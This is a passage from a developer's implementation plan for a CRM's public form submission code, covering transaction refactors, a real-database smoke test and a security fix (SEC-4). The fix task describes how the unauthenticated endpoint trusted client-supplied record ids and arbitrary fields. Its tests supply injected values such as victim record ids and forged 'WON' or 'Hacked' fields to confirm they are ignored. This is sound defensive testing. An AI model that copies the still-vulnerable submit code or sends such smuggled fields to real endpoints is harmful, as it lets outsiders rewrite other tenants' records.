  const formRow = await getPublicFormRow(identifier);
  if (!formRow || !formRow.tenantId) throw new Error("FORM_NOT_FOUND");
  const form = formatFormRecord(formRow, 0);
  if (!form.isActive) throw new Error("FORM_INACTIVE");
  const tenantId = formRow.tenantId as string;

  const configuredRateLimit = Number(form.config?.rateLimit) || 10;
  const rateLimitResult = await checkRateLimit({
    key: `form-submit:${form.id}`,
    limit: configuredRateLimit,
    windowSeconds: 60 * 60,
  });
  if (!rateLimitResult.allowed) throw new Error("RATE_LIMITED");
  await assertFeatureEnabled(tenantId, "formBuilderEnabled");
  // Read before the transaction starts: nothing may take a second pooled connection while the
  // transaction holds one (a burst of submissions used to exhaust the pool).
  // Unauthenticated public submit -- the only real enforcement boundary for a tenant-disabled
  // Opportunities module here, since the builder/placement UI only hides this cosmetically.
  const opportunityModuleEnabled = await isFeatureEnabledForTenant(tenantId, "opportunityEnabled");

  const afterCommit: CreateUnitOfWork["afterCommit"] = [];
  const submitted = await withTransaction({ id: "public-form", tenantId }, async (client) => {
    const unit: CreateUnitOfWork = { tx: client, afterCommit };
    const user = { id: "public-form", tenantId };
    // No real logged-in user submits a public form; resolve a real actor once so the
    // AuditLog/Activity writes below (which require a real "User" row, see
    // resolveFormActorId's comment) have someone real to attribute to. Automations run as them.
    const actorId = await resolveFormActorId(tenantId, formRow, client);
    const actor = { id: actorId ?? "public-form", tenantId };
    const context = payload._context && typeof payload._context === "object" ? (payload._context as Record<string, unknown>) : {};
    const moduleData = splitFormPayloadByModule(form, payload);
    const leadData = { ...payload, ...moduleData.lead };
    const warnings: string[] = [];

    let leadId: string | null = typeof context.leadId === "string" ? context.leadId : null;
    const email = typeof leadData.email === "string" ? leadData.email : typeof leadData.Email === "string" ? leadData.Email : null;
    if (!leadId && email) {
      const existingLead = await queryOne<any>(
        'select id, name, email, "ownerId" from "Lead" where "tenantId" = $1 and email = $2 limit 1',
        [tenantId, email],
        client,
      );
      if (existingLead?.id) leadId = existingLead.id;
    }

    const now = new Date().toISOString();
    if (!leadId) {
      const objectId = await getObjectId(user, "lead", client);
      const createdLead = await insertReturning<any>("Lead", {
        id: randomUUID(),
        tenantId,
        objectId,
        name: String((leadData.name ?? leadData.Name ?? "Website Lead") as string),
        email,
        phone: typeof leadData.phone === "string" ? leadData.phone : typeof leadData.Phone === "string" ? leadData.Phone : null,
        company: typeof leadData.company === "string" ? leadData.company : null,
        source: "FORM",
        // The tenant's first Open status (tenant-configurable, UI/UX plan decision 6).
        status: await resolveLeadStatusForWrite(tenantId, null, null, client),
        score: 0,
        tags: [],
        createdBy: null,
        createdAt: now,
        updatedAt: now,
      }, 'id, name, email, phone, company, source, status, score, tags, "createdBy", "createdAt", "updatedAt", "ownerId"', client);
      leadId = createdLead.id;
      // Answers mapped to the lead's custom fields ("lead.<key>").
      await saveCustomFieldValues(tenantId, "LEAD", createdLead.id, null, moduleData.lead, client, { skipInvalid: true });
      await createFormAuditLog(tenantId, actorId, "CREATE", "LEAD", createdLead.id, createdLead, client);
      const distribution = await bestEffortInTransaction(client, "form_lead_distribution", () => distributeRecord(actor, "LEAD", createdLead.id, createdLead, unit));
      const ownerId = distribution?.assignedUserId ?? createdLead.ownerId ?? null;
      const leadWithOwner = { ...createdLead, ownerId, assignedUserId: ownerId };
      await bestEffortInTransaction(client, "form_lead_webhook", () => enqueueWebhookEvent(tenantId, "LEAD_CREATED", leadWithOwner, client));
      afterCommit.push(() => runLeadCreatedAfterCommit(actor, leadWithOwner, { enquiryCall: true }));
    } else if (form.config?.duplicateAction === "UPDATE") {
      const updatePayload: Record<string, unknown> = { updatedAt: now };
      for (const key of ["name", "email", "phone", "company", "source", "status"]) {
        if (leadData[key] !== undefined && leadData[key] !== "") updatePayload[key] = leadData[key];
      }
      // A submitted status must be one of the tenant's statuses; an unknown one is ignored so a
      // public submission never fails over it.
      if (updatePayload.status !== undefined) {
        const resolved = await resolveLeadStatusForWrite(tenantId, updatePayload.status, null, client).catch(() => null);
        if (resolved) updatePayload.status = resolved;
        else delete updatePayload.status;
      }
      await updateReturning("Lead", updatePayload, 'where "tenantId" = $1 and id = $2', [tenantId, leadId], "id", client);
      await saveCustomFieldValues(tenantId, "LEAD", leadId, null, moduleData.lead, client, { skipInvalid: true });
    }

    const opportunityResult = opportunityModuleEnabled
      ? await upsertOpportunityFromFormModule({
          tenantId,
          leadId,
          opportunityId: typeof context.opportunityId === "string" ? context.opportunityId : null,
          actorId,
          data: moduleData.opportunity,
          unit,
        })
      : {
          id: null as string | null,
          warning: Object.keys(moduleData.opportunity ?? {}).length
            ? "Opportunities is disabled for this tenant; opportunity data on this form was not saved."
            : undefined,
        };
    const opportunityId = opportunityResult.id;
    if (opportunityResult.warning) warnings.push(opportunityResult.warning);

    const activityResult = await upsertActivityFromFormModule({
      tenantId,
      leadId,
      activityId: typeof context.activityId === "string" ? context.activityId : null,
      opportunityId,
      actorId,
      data: moduleData.activity,
      unit,
    });
    if (activityResult.warning) warnings.push(activityResult.warning);

    await upsertTaskFromFormModule({
      tenantId,
      leadId,
      opportunityId,
      activityId: typeof context.activityId === "string" ? context.activityId : null,
      // Read on this transaction, so it sees the owner just assigned above.
      ownerId: typeof context.ownerId === "string" ? context.ownerId : await resolveLeadOwnerId(tenantId, leadId, client),
      actorId,
      data: moduleData.task,
      unit,
    });

    const utmParams = Object.fromEntries(Object.entries(payload).filter(([key]) => key.startsWith("utm_")));
    await insertReturning("FormSubmission", {
      id: randomUUID(),
      tenantId,
      formId: form.id,
      leadId,
      opportunityId,
      data: { ...payload, _modules: moduleData, leadId, opportunityId },
      utmParams: Object.keys(utmParams).length ? utmParams : null,
      ipAddress: null,
      userAgent: null,
      referrer: null,
      status: "PROCESSED",
      spamScore: 0,
      isDuplicate: false,
      duplicateLeadId: null,
      errorMessage: null,
    }, "id", client);

    if (Object.keys(utmParams).length && leadId) {
      const touchLeadId = leadId;
      afterCommit.push(() => recordAttributionTouch(user, {
        recordType: "LEAD",
        recordId: touchLeadId,
        source: typeof utmParams.utm_source === "string" ? utmParams.utm_source : null,
        medium: typeof utmParams.utm_medium === "string" ? utmParams.utm_medium : null,
        campaign: typeof utmParams.utm_campaign === "string" ? utmParams.utm_campaign : null,
        channel: "FORM_SUBMISSION",
        metadata: { formId: form.id },
      }));
    }

    return { success: true, leadId, opportunityId, warnings };
  });
  // Committed: the follow-up work, in the order it was collected. One failing never stops the rest.
  for (const hook of afterCommit) await hook().catch((error) => console.error("Form submission follow-up failed", error));
  return submitted;
}
```
(Behaviour kept on purpose in this task: `_context`, raw payload keys and the UPDATE branch are unchanged — A2-5 fixes those. The old `enquiry.pending` variable is gone; the enquiry call now runs inside `runLeadCreatedAfterCommit` with the owner set.)

(d) `upsertOpportunityFromFormModule` (lines 778-847):
- line 784: `client?: Queryable;` → `unit: CreateUnitOfWork;`
- add as the first statement of the body (before line 786's `if (!input.leadId …`): `const client = input.unit.tx;`
- lines 792-793: replace `input.client` with `client` (2 places).
- replace lines 796-811 (the `const user` + `Promise.all`) with sequential reads (one pg client runs one query at a time):

```ts
  const user = { id: "public-form", tenantId: input.tenantId };
  const objectId = await getObjectId(user, "opportunity", client);
  const types = await query<any>(
    `select ot.id,
      coalesce(json_agg(json_build_object('id', sd.id, 'name', sd.name) order by sd."order") filter (where sd.id is not null), '[]') as stages
     from "OpportunityType" ot
     left join "StageDefinition" sd on sd."opportunityTypeId" = ot.id and sd."tenantId" = ot."tenantId"
     where ot."tenantId" = $1 and ot."isActive" = true
     group by ot.id
     order by ot."createdAt" asc`,
    [input.tenantId],
    client,
  );
```
- line 837 `}, "*", input.client);` → `}, "*", client);`
- replace lines 839-844 with:

```ts
  await saveCustomFieldValues(input.tenantId, "OPPORTUNITY", opportunity.id, selectedType.id, input.data, client, { skipInvalid: true });

  await createFormAuditLog(input.tenantId, input.actorId, "CREATE", "OPPORTUNITY", opportunity.id, opportunity, client);
  const actor = { id: input.actorId ?? "public-form", tenantId: input.tenantId };
  const distribution = await bestEffortInTransaction(client, "form_opportunity_distribution", () => distributeRecord(actor, "OPPORTUNITY", opportunity.id, opportunity, input.unit));
  const opportunityWithOwner = distribution?.assignedUserId ? { ...opportunity, ownerId: distribution.assignedUserId } : opportunity;
  await bestEffortInTransaction(client, "form_opportunity_webhook", () => enqueueWebhookEvent(input.tenantId, "OPPORTUNITY_CREATED", opportunityWithOwner, client));
  input.unit.afterCommit.push(async () => {
    await runAutomationsForEvent(actor, "OPPORTUNITY_CREATED", "OPPORTUNITY", opportunity.id, opportunityWithOwner).catch(() => undefined);
    await enqueueAppEvent(input.tenantId, "OPPORTUNITY_CREATED", opportunityWithOwner).catch(() => undefined);
  });
```
(keep the comment line 838 `// Answers mapped to …` above it.)

(e) `upsertActivityFromFormModule` (lines 849-928):
- line 856 `client?: Queryable;` → `unit: CreateUnitOfWork;`; add `const client = input.unit.tx;` as the first body statement.
- lines 871, 878, 886, 917, 918, 920: replace `input.client` with `client`.
- replace lines 921-925 with:

```ts
  const automationUser = { id: input.actorId, tenantId: input.tenantId };
  input.unit.afterCommit.push(async () => {
    await runAutomationsForEvent(automationUser, "ACTIVITY_CREATED", "ACTIVITY", activity.id, activity).catch(() => undefined);
    if (activity.opportunityId) {
      await runAutomationsForEvent(automationUser, "ACTIVITY_CREATED_ON_OPPORTUNITY", "ACTIVITY", activity.id, activity).catch(() => undefined);
    }
  });
```

(f) `upsertTaskFromFormModule` (lines 930-976):
- line 938 `client?: Queryable;` → `unit: CreateUnitOfWork;`; add `const client = input.unit.tx;` after the `if (!input.ownerId …) return null;` line.
- lines 961 and 963: `input.client` → `client`.
- replace lines 967-973 with:

```ts
  const baseRecord = { ...task, taskId: task.id, leadId: task.leadId ?? null, opportunityId: task.opportunityId ?? null, activityId: task.activityId ?? null };
  input.unit.afterCommit.push(async () => {
    if (task.opportunityId) {
      await runAutomationsForEvent(automationUser, "TASK_CREATED_ON_OPPORTUNITY", "TASK", task.id, baseRecord).catch(() => undefined);
    }
    if (task.leadId) {
      await runAutomationsForEvent(automationUser, "TASK_CREATED_ON_LEAD", "TASK", task.id, baseRecord).catch(() => undefined);
    }
  });
```

(g) `tests/forms-postgres.test.ts` lines 13-15: the code now runs `savepoint` on the client, so change the mock to

```ts
vi.mock("@/lib/db/transaction", () => ({
  withTransaction: vi.fn(async (_user, callback) => callback({ query: vi.fn().mockResolvedValue({ rows: [] }) })),
}));
```

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/forms-public-submit.test.ts tests/forms-postgres.test.ts` → all pass.

- [ ] **Step 5: Verify**
  - `npx vitest run tests/distribution-engine-postgres.test.ts tests/lead-atomic-writes.test.ts tests/automations-postgres.test.ts` → pass.
  - `npx tsc --noEmit -p .` → no errors; `npm run lint:crm` → no new warnings in `forms-postgres.ts`.
  - `npx tsx scripts/form-save-smoke.ts` → "form-save-smoke: N checks passed" (form editing untouched).
  - The real-database proof is Task A2-4.

What existing workspaces will notice: form leads now get an owner from the assignment rules (they were silently unassigned), "create task"/"log activity" automations on new form leads now run (and the visitor's submit no longer takes 30 s when such an automation exists), and webhook subscribers / installed apps now receive `LEAD_CREATED`/`OPPORTUNITY_CREATED` for form records. Workspaces that relied on form leads staying unassigned (e.g. a manual triage queue) will see them assigned — see Decision 4.

---
### Task A2-4: Real-database smoke test for form submissions (assignment + automation)  (fixes: BE-2 — proof)

**Why:** The unit tests in A2-3 mock the database; only a real Postgres shows the cross-connection behaviour (invisible uncommitted lead, FK wait, cursor drift). For a true red→green, write this script *before* doing A2-3 Step 3 and run it once (it fails at "the form lead was assigned…" and takes ~30 s on the automation check); after A2-3 it must pass.

**Files:**
- Create `scripts/form-submit-side-effects-smoke.ts` (pattern: `scripts/form-save-smoke.ts`; CI picks up every `scripts/*-smoke.ts` automatically).

**Interfaces:**
- Consumes: `createFormForTenant`, `updateFormForTenant`, `submitPublicForm` (`src/lib/repositories/forms-postgres.ts`), `createAutomationForTenant` (`src/lib/repositories/automations-postgres.ts:1206`), `createAssignmentRuleForTenant` (`src/lib/server/admin-modules.ts:368`), `getPool` (`src/lib/db/pool.ts`).
- Produces: nothing (script).

- [ ] **Step 1: Write the failing test** — create `scripts/form-submit-side-effects-smoke.ts`:

```ts
/**
 * Local-only real-database check for public form submissions (BE-2, plan A2-3): assignment runs on
 * the submission's own transaction, automations after commit.
 *   - a form lead gets an owner from a round-robin rule, and the assignment log names that owner;
 *   - a LEAD_CREATED "create task" automation creates its task, owned by the assigned rep, and its
 *     run is recorded as COMPLETED (it used to wait on the uncommitted lead until the 30 s timeout);
 *   - the form's own task gets the assigned rep as owner;
 *   - a second submission goes to the other rep; the rule's cursor and assignment log count match
 *     the assignments that really happened.
 * Temporary tenant, removed afterwards. Platform-admin actor so module checks pass.
 * Run: npx tsx scripts/form-submit-side-effects-smoke.ts
 */
import { createRequire } from "module";
import { randomUUID } from "crypto";
import assert from "node:assert/strict";
import { getPool } from "../src/lib/db/pool";
import { createFormForTenant, submitPublicForm, updateFormForTenant } from "../src/lib/repositories/forms-postgres";
import { createAutomationForTenant } from "../src/lib/repositories/automations-postgres";
import { createAssignmentRuleForTenant } from "../src/lib/server/admin-modules";

const require = createRequire(import.meta.url);
const d = require("./db-utils.js");

async function main() {
  for (const url of [d.directDatabaseUrl(), d.appDatabaseUrl()]) assert.ok(["localhost", "127.0.0.1"].includes(new URL(url).hostname), "Local database required");
  const pool = getPool();
  const q = (sql: string, args: unknown[] = []) => pool.query(sql, args);
  let checks = 0;
  const check = (value: unknown, label: string) => { assert.ok(value, label); checks++; };

  const tenantId = randomUUID();
  const roleId = randomUUID();
  const adminId = randomUUID();
  const repA = randomUUID();
  const repB = randomUUID();
  const admin = { id: adminId, tenantId, isPlatformAdmin: true };
  try {
    await q(`insert into "Tenant" (id, name, "updatedAt") values ($1, 'Form submit smoke', now())`, [tenantId]);
    await q(`insert into "Role" (id, "tenantId", name, permissions, "updatedAt") values ($1, $2, 'Smoke admin', '{"recordAccess":"ALL"}', now())`, [roleId, tenantId]);
    for (const [id, label] of [[adminId, "admin"], [repA, "rep-a"], [repB, "rep-b"]]) {
      await q(`insert into "User" (id, "tenantId", email, name, password, "roleId", "updatedAt") values ($1, $2, $3, $4, 'x', $5, now())`, [id, tenantId, `form.${label}.${id.slice(0, 6)}@smoke.invalid`, `Smoke ${label}`, roleId]);
    }

    // Highest priority so any rule seeded for a new workspace can't win.
    const rule: any = await createAssignmentRuleForTenant(admin as any, {
      name: "Form round robin",
      entityType: "LEAD",
      type: "ROUND_ROBIN",
      priority: 1000,
      isDefault: true,
      config: { userPool: [repA, repB] },
    });
    await createAutomationForTenant(admin as any, {
      name: "New form lead follow-up",
      trigger: { type: "LEAD_CREATED" },
      isActive: true,
      workflow: {
        nodes: [
          { id: "t", type: "custom", data: { type: "trigger", label: "Start" } },
          { id: "task", type: "custom", data: { type: "create_task", label: "Task", title: "Call the new applicant" } },
        ],
        edges: [{ id: "e1", source: "t", target: "task" }],
      },
    });
    const form: any = await createFormForTenant(admin as any, { name: "Smoke admissions" });
    await updateFormForTenant(admin as any, form.id, {
      config: {
        fields: [
          { id: "name", type: "TEXT", label: "Name", mapping: "lead.name" },
          { id: "email", type: "EMAIL", label: "Email", mapping: "lead.email" },
          { id: "followup", type: "TEXT", label: "Follow-up", mapping: "task.title", sourceModule: "task" },
        ],
      },
    });

    const submit = async (n: number) => {
      const started = Date.now();
      const result: any = await submitPublicForm(form.id, {
        "lead.name": `Applicant ${n}`,
        "lead.email": `applicant${n}.${tenantId.slice(0, 6)}@smoke.invalid`,
        "task.title": `Form follow-up ${n}`,
      });
      return { result, ms: Date.now() - started };
    };
    const ownerOf = async (leadId: string) => (await q(`select "ownerId" from "Lead" where id = $1`, [leadId])).rows[0]?.ownerId ?? null;

    const first = await submit(1);
    check(first.ms < 10_000, `the first submission finished in ${first.ms} ms (no wait on an uncommitted lead)`);
    const owner1 = await ownerOf(first.result.leadId);
    check(owner1 === repA || owner1 === repB, "the form lead was assigned to a rep in the round-robin pool");
    const log1 = (await q(`select "assignedToId" from "AssignmentLog" where "tenantId" = $1 and "entityId" = $2`, [tenantId, first.result.leadId])).rows;
    check(log1.length === 1 && log1[0].assignedToId === owner1, "exactly one assignment log row, naming the lead's real owner");
    const autoTask = (await q(`select "ownerId" from "Task" where "tenantId" = $1 and "leadId" = $2 and title = 'Call the new applicant'`, [tenantId, first.result.leadId])).rows;
    check(autoTask.length === 1 && autoTask[0].ownerId === owner1, "the LEAD_CREATED automation created its task, owned by the assigned rep");
    const runs = (await q(
      `select e.status from "AutomationExecution" e join "AutomationV2" a on a.id = e."automationId"
       where e."tenantId" = $1 and e."entityId" = $2 and a.name = 'New form lead follow-up'`,
      [tenantId, first.result.leadId],
    )).rows;
    check(runs.length === 1 && runs[0].status === "COMPLETED", "the automation run is recorded as COMPLETED, not FAILED");
    const formTask = (await q(`select "ownerId" from "Task" where "tenantId" = $1 and "leadId" = $2 and title = 'Form follow-up 1'`, [tenantId, first.result.leadId])).rows;
    check(formTask.length === 1 && formTask[0].ownerId === owner1, "the form's own task is owned by the rep assigned in the same transaction");

    const second = await submit(2);
    check(second.ms < 10_000, `the second submission finished in ${second.ms} ms`);
    const owner2 = await ownerOf(second.result.leadId);
    check((owner2 === repA || owner2 === repB) && owner2 !== owner1, "the second form lead went to the other rep");
    const cursor = Number((await q(`select "roundRobinCursor" from "AssignmentRule" where id = $1`, [rule.id])).rows[0].roundRobinCursor);
    check(cursor === 1, "the rule's cursor moved exactly twice from its start (-1 -> 0 -> 1)");
    const logCount = Number((await q(`select count(*) from "AssignmentLog" where "tenantId" = $1 and "ruleId" = $2`, [tenantId, rule.id])).rows[0].count);
    check(logCount === 2, "two assignment log rows for two form leads (none for an assignment that didn't land)");

    console.log(`form-submit-side-effects-smoke: ${checks} checks passed`);
  } finally {
    const tables = (await q(`select table_name from information_schema.columns where table_schema = 'public' and column_name = 'tenantId'`)).rows.map((row) => row.table_name as string);
    for (let pass = 0; pass < 4; pass++) for (const table of tables) await q(`delete from "${table.replaceAll('"', '""')}" where "tenantId" = $1`, [tenantId]).catch(() => undefined);
    await q(`delete from "Tenant" where id = $1`, [tenantId]);
  }
}

main()
  .catch((error) => { console.error(error); process.exitCode = 1; })
  .finally(() => process.exit(process.exitCode ?? 0));
```

- [ ] **Step 2: Run it, expected failure** (only meaningful before A2-3 Step 3)
  `npx tsx scripts/form-submit-side-effects-smoke.ts`
  Expected on the old code: `AssertionError: the form lead was assigned to a rep in the round-robin pool` (owner is `null` while the AssignmentLog row and the cursor advanced). If A2-3 is already done, skip to Step 4.

- [ ] **Step 3: Implementation** — none beyond A2-1…A2-3 (this task is the proof). If a check fails after A2-3: "assigned" → check `distributeRecord` got `unit` and `isModuleEnabledForTenant(…, unit.tx)`; "automation … COMPLETED" → check `runLeadCreatedAfterCommit` is pushed to `afterCommit` and not awaited inside the transaction.

- [ ] **Step 4: Run tests, expected pass**
  `npx tsx scripts/form-submit-side-effects-smoke.ts` → `form-submit-side-effects-smoke: 10 checks passed`, in a few seconds.

- [ ] **Step 5: Verify**
  - `psql "$DATABASE_URL" -c "select count(*) from \"Tenant\" where name = 'Form submit smoke'"` → `0` (cleanup ran).
  - `npx tsx scripts/form-save-smoke.ts` → passes.

---

### Task A2-5: The public submit only uses the form's own answers  (fixes: SEC-4)

> **Coordinator note (2026-12-04):** this task was written before the owner's phone-standardisation work (`src/lib/phone.ts`, `tenantPhoneForStorage`, `Lead.phoneReviewReason`). When you carry it out:
> - store phones through `tenantPhoneForStorage`, which becomes E.164 after A9;
> - make the update branch keep clearing `phoneReviewReason` whenever it writes a phone;
> - A8-2 later passes in an already-validated, normalised phone, so keep the call idempotent.
>
> `tests/forms-postgres.test.ts` needs `jsonbParam` added to its `@/lib/db/query` mock. A2-9's `publicFormView` must include `defaultPhoneCountry` (A8-2 adds it back).

**Why:** The unauthenticated endpoint trusts `_context.leadId/opportunityId/activityId/ownerId` and any payload key (`status`, `source`, or a raw `lead.status`/`opportunity.stageId` that isn't a field on the form), so anyone holding a record id — or a student's email on an UPDATE-mode form — can rewrite leads, opportunities and activities. After this task the public path reads only answers to the form's fields, never accepts record ids, never writes status/source, and in UPDATE mode never replaces a phone the lead already has. The submission core is split out (`writeFormSubmission`) so the signed-in contextual route (A2-6) can reuse it with verified record links.

**Must ship together with A2-6**: until A2-6 lands, the in-CRM contextual panel's fallback still posts `_context` to the public endpoint, and those fills would be saved as new, unlinked leads.

**Files:**
- Create `src/lib/forms/form-answers.ts` (pure; moved and tightened `splitFormPayloadByModule`, plus `formAnswersOnly`, `formModulesAnswered`, `FORM_HONEYPOT_FIELD` used in A2-10).
- Modify `src/lib/repositories/forms-postgres.ts`: `submitPublicForm` (the A2-3 version) → split into `writeFormSubmission` + thin `submitPublicForm`; delete the local `splitFormPayloadByModule` (original lines 737-770); `upsertOpportunityFromFormModule` (original 778-847) → `createOpportunityFromFormModule` without the update-by-id branch (original 787-795); `upsertActivityFromFormModule` (original 849-928) → `createActivityFromFormModule` without the update-by-id branch (original 858-876).
- Modify `src/components/forms/public-form-renderer.tsx:230-234` (stop sending `_context`).
- Test: append to `tests/forms-public-submit.test.ts`; create `tests/form-answers.test.ts`.

**Interfaces:**
- Produces (`src/lib/forms/form-answers.ts`): `type FormModule = "lead" | "opportunity" | "activity" | "task"`; `type FormModuleData = Record<FormModule, Record<string, unknown>>`; `splitFormPayloadByModule(form: any, payload: Record<string, unknown>): FormModuleData`; `formAnswersOnly(form: any, payload: Record<string, unknown>): Record<string, unknown>`; `formModulesAnswered(data: FormModuleData): FormModule[]`; `const FORM_HONEYPOT_FIELD = "hp_website_url"`.
- Produces (`forms-postgres.ts`): `export type FormSubmissionLink = { leadId: string | null; opportunityId: string | null; activityId: string | null }`; internal `writeFormSubmission(input: FormSubmissionWrite)`; `submitPublicForm(identifier, payload)` unchanged signature.

- [ ] **Step 1: Write the failing tests**

Create `tests/form-answers.test.ts`:

```ts
import { describe, expect, it } from "vitest";
import { formAnswersOnly, formModulesAnswered, splitFormPayloadByModule } from "@/lib/forms/form-answers";

const form = {
  config: {
    fields: [
      { id: "f1", label: "Email", mapping: "lead.email" },
      { id: "f2", label: "Course", mapping: "opportunity.title", sourceModule: "opportunity" },
      { id: "f3", label: "City" },
      { id: "f4", label: "Notes", mapping: "activity.notes", sourceModule: "activity", activityTypeId: "type-visit" },
    ],
  },
};

describe("form answers (SEC-4)", () => {
  it("groups answers to the form's fields by record type", () => {
    const data = splitFormPayloadByModule(form, { "lead.email": "a@b.in", "opportunity.title": "MBA", City: "Pune", "activity.notes": "hi" });
    expect(data).toEqual({ lead: { email: "a@b.in", City: "Pune" }, opportunity: { title: "MBA" }, activity: { notes: "hi", typeId: "type-visit" }, task: {} });
    expect(formModulesAnswered(data)).toEqual(["lead", "opportunity", "activity"]);
  });

  it("ignores every key that isn't a field on the form", () => {
    const data = splitFormPayloadByModule(form, {
      "lead.email": "a@b.in",
      status: "WON",
      source: "Hacked",
      "lead.status": "WON",
      "opportunity.stageId": "stage-x",
      "task.title": "Injected",
      _context: { leadId: "victim" },
    });
    expect(data).toEqual({ lead: { email: "a@b.in" }, opportunity: {}, activity: {}, task: {} });
  });

  it("keeps only answers to form fields for the stored submission, keyed by mapping or label", () => {
    expect(formAnswersOnly(form, { "lead.email": "a@b.in", City: "Pune", status: "WON", _context: { leadId: "victim" }, empty: "" })).toEqual({ "lead.email": "a@b.in", City: "Pune" });
  });
});
```

Append to `tests/forms-public-submit.test.ts`:

```ts
describe("submitPublicForm: only the form's own answers are used (SEC-4)", () => {
  const allCalls = () => [...db.query.mock.calls, ...db.queryOne.mock.calls, ...db.execute.mock.calls];
  const sqlCalls = (fragment: string) => allCalls().filter((call) => String(call[0]).includes(fragment));
  const allValuesText = () =>
    allCalls()
      .flatMap((call) => (Array.isArray(call[1]) ? call[1] : []))
      .map((value) => (typeof value === "string" ? value : JSON.stringify(value)))
      .join("\n");

  it("ignores _context record ids: nothing is looked up, updated or linked by them", async () => {
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitPublicForm("form-1", {
      "lead.email": "student@example.com",
      "opportunity.title": "MBA",
      "activity.notes": "Call me",
      "task.title": "Call",
      _context: { leadId: "victim-lead", opportunityId: "victim-opp", activityId: "victim-activity", ownerId: "victim-owner" },
    });

    expect(result.leadId).toBe("lead-1");
    const text = allValuesText();
    for (const id of ["victim-lead", "victim-opp", "victim-activity", "victim-owner"]) expect(text.includes(id), id).toBe(false);
    expect(sqlCalls('update "Opportunity"')).toHaveLength(0);
    expect(sqlCalls('update "Activity"')).toHaveLength(0);
  });

  it("ignores payload keys that are not fields on the form (status, source, raw module keys)", async () => {
    routeDb({ form: { ...FORM, fields: [{ id: "email", label: "Email", mapping: "lead.email" }] } });
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    await submitPublicForm("form-1", {
      "lead.email": "student@example.com",
      status: "WON",
      source: "Hacked",
      "lead.status": "WON",
      "opportunity.stageId": "stage-x",
      "task.title": "Injected",
    });

    expect(JSON.stringify(sqlCalls('insert into "Lead"')[0][1])).not.toMatch(/WON|Hacked/);
    expect(sqlCalls('insert into "Opportunity"')).toHaveLength(0);
    expect(sqlCalls('insert into "Task"')).toHaveLength(0);
    expect(JSON.stringify(sqlCalls('insert into "FormSubmission"')[0][1])).not.toMatch(/WON|Hacked|stage-x|Injected/);
  });

  const UPDATE_FORM = {
    ...FORM,
    config: { duplicateAction: "UPDATE" },
    duplicateAction: "UPDATE",
    fields: [
      { id: "name", label: "Name", mapping: "lead.name" },
      { id: "email", label: "Email", mapping: "lead.email" },
      { id: "phone", label: "Phone", mapping: "lead.phone" },
    ],
  };

  function withExistingPhone(phone: string | null) {
    routeDb({ form: UPDATE_FORM, existingLead: { id: "lead-existing" } });
    const base = db.queryOne.getMockImplementation()!;
    db.queryOne.mockImplementation(async (sql: string, values?: unknown[]) =>
      String(sql).includes('select phone, company from "Lead"') ? { phone, company: null } : base(sql, values),
    );
  }

  it("UPDATE mode: changes only answered form fields, never status/source, and never replaces an existing phone", async () => {
    withExistingPhone("+919800000001");
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitPublicForm("form-1", { "lead.name": "Asha R", "lead.email": "student@example.com", "lead.phone": "+919999999999", status: "WON", source: "Hacked" });

    expect(result.leadId).toBe("lead-existing");
    expect(sqlCalls('insert into "Lead"')).toHaveLength(0);
    const updates = sqlCalls('update "Lead"');
    expect(updates).toHaveLength(1);
    expect(String(updates[0][0])).toContain('"name" =');
    expect(String(updates[0][0])).not.toMatch(/"phone" =|"status" =|"source" =|"email" =/);
    expect(updates[0][1]).toContain("Asha R");
  });

  it("UPDATE mode fills in a phone the existing lead doesn't have yet", async () => {
    withExistingPhone(null);
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    await submitPublicForm("form-1", { "lead.email": "student@example.com", "lead.phone": "+919999999999" });

    const updates = sqlCalls('update "Lead"');
    expect(updates).toHaveLength(1);
    expect(String(updates[0][0])).toContain('"phone" =');
    expect(updates[0][1]).toContain("+919999999999");
  });
});
```

- [ ] **Step 2: Run them, expected failure**
  `npx vitest run tests/form-answers.test.ts tests/forms-public-submit.test.ts`
  Expected: `form-answers.test.ts` fails to import (`Cannot find module '@/lib/forms/form-answers'`); in `forms-public-submit.test.ts` the `_context` test finds `victim-lead` in the query values, the raw-keys test finds `WON`/`stage-x`/`Injected`, and the UPDATE test finds `"phone" =`, `"status" =`, `"source" =`.

- [ ] **Step 3: Implementation**

(a) Create `src/lib/forms/form-answers.ts`:

```ts
// What a form submission may contain: answers to the fields on the form, nothing else (SEC-4).
// Shared by the public submit, the signed-in contextual fill and their tests. No database.

export type FormModule = "lead" | "opportunity" | "activity" | "task";
export type FormModuleData = Record<FormModule, Record<string, unknown>>;

const MODULES: FormModule[] = ["lead", "opportunity", "activity", "task"];

// A hidden field the public renderer adds; people never see or fill it (SEC-13, used in A2-10).
export const FORM_HONEYPOT_FIELD = "hp_website_url";

type FieldLike = { id?: string; label?: string; mapping?: string; sourceModule?: string; module?: string; activityTypeId?: string };

function fieldsOf(form: any): FieldLike[] {
  return Array.isArray(form?.config?.fields) ? form.config.fields : [];
}

// The renderer sends each answer under the field's mapping (else its label); the in-CRM panel also
// under its id.
function answerFor(field: FieldLike, payload: Record<string, unknown>) {
  const value = (field.mapping ? payload[field.mapping] : undefined) ?? (field.label ? payload[field.label] : undefined) ?? (field.id ? payload[field.id] : undefined);
  return value === "" ? undefined : value;
}

// Answers grouped by the record they belong to, keyed by field name. Only fields on the form are
// read: any other key in the payload (status, source, "lead.status", "_context", ...) is ignored.
export function splitFormPayloadByModule(form: any, payload: Record<string, unknown>): FormModuleData {
  const output: FormModuleData = { lead: {}, opportunity: {}, activity: {}, task: {} };
  for (const field of fieldsOf(form)) {
    const rawValue = answerFor(field, payload);
    if (rawValue === undefined) continue;
    const sourceModule = String(field.sourceModule ?? field.module ?? "").toLowerCase();
    const mapping = String(field.mapping ?? "");
    const [moduleFromMapping, fieldFromMapping] = mapping.includes(".") ? mapping.split(".", 2) : ["", mapping];
    const moduleName = (sourceModule || moduleFromMapping || "lead").toLowerCase() as FormModule;
    const fieldName = fieldFromMapping || mapping || field.label;
    if (!fieldName || !MODULES.includes(moduleName)) continue;
    output[moduleName][fieldName] = rawValue;
    // Opportunity Type comes only from the real selector field's answer
    // ("opportunity.opportunityTypeId"); authoring-time tags never leak into it.
    if (moduleName === "activity" && field.activityTypeId) output.activity.typeId = field.activityTypeId;
  }
  return output;
}

// The answers as kept on FormSubmission.data: one entry per answered field.
export function formAnswersOnly(form: any, payload: Record<string, unknown>): Record<string, unknown> {
